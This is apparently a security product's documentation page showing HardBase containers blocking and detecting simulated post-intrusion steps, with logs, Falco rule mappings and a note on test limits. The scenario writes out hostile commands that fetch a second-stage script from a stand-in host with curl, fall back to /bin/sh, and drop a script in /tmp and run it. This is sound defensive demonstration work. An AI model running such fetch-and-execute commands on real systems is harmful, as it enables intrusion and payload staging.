# Detection demonstration: an RCE against a HardBase container

[日本語](detection-demo.ja.md)

> This test ran with blocking off and uses a service that is not in the repository. To see blocking
> on, and to run a demo yourself, start with the [README](../README.md#see-it-stop-an-attack).

This page shows HardBase defending a service that is **deliberately vulnerable**, and
captures what the hardening blocks and what the monitor reports. Every log below is real output
captured in this repository.

> **What we actually did.** We did *not* write or run a real buffer-overflow exploit. We built
> a throwaway service with an HTTP endpoint that, when called, performs the moves an attacker's
> payload would run *after* a memory-corruption RCE (fetch a second stage with `curl`, drop and
> run a script with `echo`). The point of the test is the defense and detection of that
> post-intrusion behavior, not the exploitation step. The vulnerable service is **not** part of
> the shipped images — a HardBase product repository should never contain a service with an
> intentional command-execution endpoint.

## The scenario

Assume an attacker has already achieved RCE through a memory-corruption bug (the step we do not
reproduce). Their payload now tries the usual post-exploitation moves, which our endpoint
performs directly:

1. **Download a second stage** — `curl http://203.0.113.7/x.sh` (and fall back to `/bin/sh`).
2. **Drop code to disk and run it** — `echo` a script to `/app`, `/etc`, then `/tmp`, and
   execute it.

The service runs as a normal HardBase container: built on `base-static`, read-only root, all
capabilities dropped, `no-new-privileges`, and `/tmp` mounted `noexec,nosuid,nodev` — exactly
the `x-hardening` profile the full-stack example uses.

## What the hardening does

The payload reports the outcome of each step. Captured from the running container:

```text
[BLOCKED] exec curl http://203.0.113.7/x.sh -> exec: "curl": executable file not found in $PATH
[BLOCKED] exec /bin/sh -c 'id'              -> fork/exec /bin/sh: no such file or directory
[BLOCKED] write code to /app/x.sh           -> open /app/x.sh: read-only file system
[BLOCKED] write code to /etc/x.sh           -> open /etc/x.sh: read-only file system
[RAN]     write code to /tmp/x.sh           -> ok
[BLOCKED] exec /tmp/x.sh                     -> fork/exec /tmp/x.sh: permission denied
```

![An RCE payload is blocked at every step inside a HardBase container](assets/detection-proof.png)

| Attacker step | Result | Why |
| --- | --- | --- |
| `exec curl …` | blocked | `curl` is not in the image |
| `exec /bin/sh …` | blocked | no shell in the image |
| write to `/app`, `/etc` | blocked | read-only root filesystem |
| write to `/tmp` | **succeeds** | `/tmp` is the one writable path (tmpfs) |
| `exec /tmp/x.sh` | blocked | `/tmp` is mounted `noexec` |

The one thing the attacker *can* do — write a file to `/tmp` — leads nowhere: the file cannot
be executed, and it is gone when the container restarts. No second stage, no shell, nothing
persisted, nothing executed.

## What the monitor reports

There are two monitoring layers, and it matters which one sees which step:

- **sentinel** reads the **Docker event stream** (through the enforcer). It sees
  operations on the Docker API — `docker exec`, `docker run` — but **not** what happens inside a
  running process.
- **Falco** reads the **kernel syscall stream**. It is the only layer that sees the
  in-container payload steps (the `execve`/`open` calls the service process makes).

### Covered per step

Legend: **confirmed live** = the event was actually captured in this test; **rule-validated**
= the rule that catches it is present and loads, but no live alert was captured here because
Falco's eBPF probe could not start in this environment (see the note below).

| Step the payload ran | Blocked by | Rule that reports it | Layer | Status in this test |
| --- | --- | --- | --- | --- |
| `exec curl …` (failed) | no `curl` in image | `HardBase Failed Exec` (error) | Falco | rule-validated |
| `exec /bin/sh …` (failed) | no shell in image | `HardBase Failed Exec` (error) | Falco | rule-validated |
| write `/app/x.sh` (failed) | read-only root | `HardBase Denied Write` (warning) | Falco | rule-validated |
| write `/etc/x.sh` (failed) | read-only root | `HardBase Denied Write` (warning) | Falco | rule-validated |
| write `/tmp/x.sh` (succeeded) | — `/tmp` is allowed | *no alert — by design* (`/tmp` is in `writable`) | — | n/a |
| `exec /tmp/x.sh` (failed) | `/tmp` is `noexec` | `HardBase Failed Exec` (error) | Falco | rule-validated |

Notes on the mapping:

- A **blocked `execve`** (no `curl`, no shell, or `noexec` on `/tmp`) is caught by
  `HardBase Failed Exec`, which keys on a failed `execve` (`evt.rawres < 0`). The critical
  `HardBase Fileless Or Tmp Execution` rule fires only on a **successful** execution from
  `/tmp`; here the attempt failed, so `Failed Exec` is the rule that applies.
- A **write refused by the read-only filesystem** is now caught by the new `HardBase Denied
  Write` rule (`open` for write that fails with `EROFS`). Without it there is no alert, because
  the default `Unexpected File Write` rule matches only **successful** writes to a disallowed
  path (its `open_write` macro requires a valid file descriptor). So this step was previously
  "blocked but silent"; the new rule makes the blocked attempt visible.

These rules are generated from / shipped in
[`policies/falco/hardbase_rules.yaml`](../policies/falco/hardbase_rules.yaml), and they load
cleanly alongside Falco's default rule set:

```text
/etc/falco/rules.d/hardbase_rules.yaml | schema validation: ok
/etc/falco/rules.d/hardbase_rules.yaml: Ok, with warnings
```

### sentinel events that *were* captured live

The payload steps above are in-container, so sentinel does not see them. What sentinel **did**
report live, from the Docker event stream, were **separate host-side probes** — an operator
with Docker access running `docker exec` and `docker run`. These fire even though the command
fails for lack of a shell or `curl`, because sentinel sees the Docker API call, not the result:

```json
{"type":"detection.container_exec","severity":"high","source":"docker","rule":"exec-into-container",
 "message":"Unexpected exec into a HardBase container: vuln-demo","process":{"cmdline":"/bin/sh "}}
{"type":"detection.container_exec","severity":"high","source":"docker","rule":"exec-into-container",
 "container":{"name":"vuln-demo"},"process":{"cmdline":"/tmp/x.sh "}}
{"type":"detection.hardening_violation","severity":"high","source":"docker",
 "container":{"name":"demo-violation"},
 "details":{"violations":"rootfs_writable,runs_as_root,no_new_privileges_missing"}}
```

Captured live against the full-stack example — an operator tries a shell, then `curl` (both via
`docker exec`), then starts an image with its hardening removed, and each appears in the
`sentinel` stream:

![sentinel reporting docker exec attempts and a hardening violation in real time](assets/demo.gif)

So: the `high` sentinel alerts correspond to **host-side `docker exec` / `docker run`**, not to
the in-container payload. Detecting the in-container steps is Falco's job (table above).

## Where the detections go: your SIEM

Every detection — sentinel's own and Falco's — leaves through sentinel and reaches the same
destinations:

```text
Falco (in-container)  --HTTP POST-->  sentinel:2801/falco
sentinel (Docker events) ------------>  sentinel
                                          |  normalises to one OCSF-style event
                                          +--> stdout (JSON Lines)
                                          +--> syslog  (RFC 5424: udp / tcp / tls)
                                          +--> webhook (raw JSON or Splunk HEC)
```

Falco posts its alerts to sentinel, which re-emits them as `detection.runtime` and fans them out
to every configured output at once, with `MIN_SEVERITY` filtering. Configure the destinations in
`.env` (`SYSLOG_ADDR`, `WEBHOOK_URL` / `WEBHOOK_AUTH` / `WEBHOOK_FORMAT`, `MIN_SEVERITY`). The
transport is verified by `make test-logging`, which confirms `detection.*` events arrive over
both syslog (TCP) and the webhook.

## Honest note on the test environment

Falco's kernel probe could **not** be started in the cloud container used for this test. The
modern eBPF engine needs to raise the locked-memory limit, which this sandbox does not permit:

```text
Opening 'syscall' source with modern BPF probe.
[libs]: libpman: unable to bump RLIMIT_MEMLOCK to RLIM_INFINITY (errno: 1 | message: Operation not permitted)
An error occurred in an event source, forcing termination...
Error: unable to configure the libpman state.
```

So, in this environment:

- **Confirmed live:** the hardening outcomes above, and the `sentinel` `detection.container_exec`
  and `detection.hardening_violation` events (these come from the Docker event stream and need
  no eBPF).
- **Rule-validated only:** every Falco rule in the per-step table — `HardBase Failed Exec` and
  the new `HardBase Denied Write`. Their syntax and loading are verified, but capturing a live
  Falco alert for the in-container steps needs a regular Linux host with eBPF/BTF (kernel 5.8+)
  and permission to run a privileged container, where `docker compose --profile falco up -d`
  enables them. We have not observed these rules fire on live traffic; the table marks them
  accordingly.

## Reproduce it

On an eBPF-capable Linux host, build a small service with a command-execution endpoint on a
`base-static` image using the same `x-hardening` profile, enable Falco, and trigger the
endpoint:

```sh
cd examples/full-stack
docker compose --profile falco up -d
# drive the vulnerable endpoint, then:
docker compose logs sentinel | grep detection   # exec + hardening violations
docker compose logs falco                        # in-container failed-exec / tmp-exec alerts
```
